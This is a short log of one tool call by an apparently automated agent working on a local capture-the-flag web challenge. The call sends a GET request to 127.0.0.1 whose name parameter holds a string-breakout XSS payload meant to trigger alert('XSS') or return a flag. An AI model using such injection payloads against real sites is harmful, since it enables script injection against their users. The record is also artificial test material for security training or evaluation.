# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success if response shows alert('XSS') was captured or flag returned instead of TypeError; if TypeError means quotes are escaped or input not in eval string","directly_call_identifier":"eval_string_breakout_alert","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"XSS","method":"GET","query-params":"name=XSS\");alert(\"XSS\")//","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32801/page"}}
```

